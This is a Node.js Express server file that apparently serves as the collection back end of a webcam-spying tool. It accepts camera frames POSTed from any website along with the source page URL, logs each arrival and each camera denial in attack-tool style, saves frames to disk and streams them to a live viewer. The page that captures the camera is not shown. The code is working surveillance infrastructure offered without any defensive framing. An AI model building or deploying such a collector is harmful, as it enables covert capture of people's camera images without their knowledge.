const express = require("express");
const fs = require("fs");
const path = require("path");
const app = express();

app.use(express.json({ limit: "20mb" }));

app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

let latestFrame = null;
let frameCount = 0;

app.post("/upload", (req, res) => {
  const { img, url } = req.body;
  if (!img) return res.send("no image");

  latestFrame = img;
  frameCount++;
  process.stdout.write(
    `\r[+] Frames received: ${frameCount}  from: ${url || "?"}`,
  );

  // save every 10th frame to disk
  if (frameCount % 10 === 0) {
    const dir = path.join(__dirname, "webcam_frames");
    if (!fs.existsSync(dir)) fs.mkdirSync(dir);
    const raw = Buffer.from(img.split(",")[1], "base64");
    fs.writeFileSync(path.join(dir, Date.now() + ".jpg"), raw);
  }

  res.send("ok");
});

app.post("/denied", (req, res) => {
  console.log(`\n[-] Camera denied — ${req.body.reason}`);
  res.send("ok");
});

app.get("/api/frame", (req, res) => {
  res.json({ frame: latestFrame, count: frameCount });
});

// live viewer
app.get("/", (req, res) => {
  res.setHeader("Content-Type", "text/html");
  res.send(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>Webcam Live</title>
<style>
  * { box-sizing:border-box; margin:0; padding:0; }
  body { background:#0d0d0d; color:#ccc; font-family:monospace; display:flex; flex-direction:column; align-items:center; padding:40px; gap:16px; }
  h1 { font-size:14px; color:#e8e8e8; letter-spacing:.1em; }
  #status { font-size:12px; color:#555; }
  #status.live { color:#4ade80; }
  .dot { display:inline-block; width:7px; height:7px; border-radius:50%; background:#4ade80; margin-right:6px; animation:pulse 1s infinite; }
  @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:.2} }
  #viewer { width:640px; max-width:95vw; border:1px solid #222; border-radius:6px; background:#111; aspect-ratio:4/3; display:flex; align-items:center; justify-content:center; overflow:hidden; }
  #feed { width:100%; height:100%; object-fit:contain; display:none; }
  #placeholder { color:#333; font-size:13px; }
  #counter { font-size:11px; color:#555; }
</style>
</head>
<body>
  <h1>WEBCAM LIVE VIEW</h1>
  <div id="status">waiting for stream...</div>
  <div id="viewer">
    <img id="feed" src="">
    <span id="placeholder">no stream yet</span>
  </div>
  <div id="counter">frames: 0</div>

<script>
  var feed = document.getElementById('feed');
  var placeholder = document.getElementById('placeholder');
  var status = document.getElementById('status');
  var counter = document.getElementById('counter');
  var prev = 0;

  setInterval(function() {
    fetch('/api/frame')
      .then(function(r){ return r.json(); })
      .then(function(d) {
        counter.textContent = 'frames: ' + d.count;
        if (d.frame) {
          feed.src = d.frame;
          feed.style.display = 'block';
          placeholder.style.display = 'none';
          if (d.count !== prev) {
            status.innerHTML = '<span class="dot"></span>LIVE';
            status.className = 'live';
            prev = d.count;
          }
        }
      }).catch(function(){});
  }, 500);
</script>
</body>
</html>`);
});

app.listen(3000, "0.0.0.0", () => {
  console.log(`
server running on http://localhost:3000
  `);
});
